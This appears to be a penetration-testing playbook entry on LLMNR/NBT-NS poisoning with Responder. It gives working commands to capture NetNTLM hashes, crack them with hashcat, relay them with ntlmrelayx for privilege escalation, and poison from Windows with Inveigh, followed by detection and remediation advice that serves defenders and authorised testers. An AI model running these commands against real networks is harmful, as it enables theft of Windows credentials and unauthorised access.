---
id: CA-LLMNR-RESPONDER
title: "LLMNR/NBT-NS Poisoning & NetNTLM Capture (Responder)"
category: credential-access
attack: ["T1557.001", "T1040"]
platforms: ["network", "windows", "ad"]
tags: ["responder", "llmnr", "ntlm", "relay", "mitm"]
tools: ["responder", "impacket", "inveigh", "hashcat"]
risk: high
---
# LLMNR/NBT-NS Poisoning & NetNTLM Capture (Responder)

> **ATT&CK:** T1557.001, T1040 · **Category:** Credential Access · **Platforms:** network, windows, ad · **OPSEC risk:** high

## Overview

When Windows fails DNS resolution it falls back to broadcast/multicast name services (LLMNR, NBT-NS, mDNS). By answering those requests, an attacker on the LAN poses as the sought host; victims then authenticate, leaking NetNTLMv1/v2 challenge-response hashes that are cracked offline or relayed to other hosts. It is a staple of internal pentests for gaining an initial foothold without any exploit.

## Commands

```bash
# Poison LLMNR/NBT-NS/mDNS, run the WPAD rogue proxy (-w), answer DHCP (-d), verbose (-v), capturing NetNTLM hashes.
responder -I <INTERFACE> -dwv
# Collected NetNTLMv2 hashes land in Responder's logs directory.
cat /usr/share/responder/logs/*-NTLMv2-SSP-*.txt
# Crack NetNTLMv2 (mode 5600); NetNTLMv1 is mode 5500.
hashcat -m 5600 -a 0 netntlmv2.txt <WORDLIST>
# Relay captured auth to hosts lacking SMB signing (set SMB/HTTP = Off in Responder.conf first).
impacket-ntlmrelayx -tf targets.txt -smb2support
# Relay to LDAP for ACL abuse/privilege escalation when channel binding is absent.
impacket-ntlmrelayx -t ldap://<DC> --escalate-user <USER>
# Inveigh: the PowerShell/C# equivalent for poisoning from a Windows foothold.
Invoke-Inveigh -ConsoleOutput Y -NBNS Y -mDNS Y
```

## Detection & OPSEC

Injecting spoofed responses is detectable at the network layer: Zeek/Suricata and purpose-built canaries catch it, and defenders commonly plant a bogus hostname and alert on any machine that answers (Responder replies to a name that should never resolve). Poisoning touches LLMNR (UDP 5355), NBT-NS (UDP 137) and mDNS (UDP 5353); relays create anomalous authentications from the attacker's IP (Security 4624/4625, 4648) and SMB access patterns. It is noisy and interactive, so it stands out on a monitored segment.

## Remediation

Disable LLMNR via GPO (Turn Off Multicast Name Resolution) and disable NBT-NS on all adapters (DHCP option 001 or per-NIC), plus mDNS where unused, so the fallback never happens. Enforce SMB signing (required) and LDAP signing + channel binding (EPA) to break relaying, and enable Extended Protection for Authentication on web/ADCS endpoints. Segment VLANs, deploy an LLMNR/NBT-NS canary, and alert on hosts answering multicast name queries and on NTLM where Kerberos is expected.

## References

- https://attack.mitre.org/techniques/T1557/001/
- https://github.com/lgandx/Responder
- https://book.hacktricks.xyz/generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks

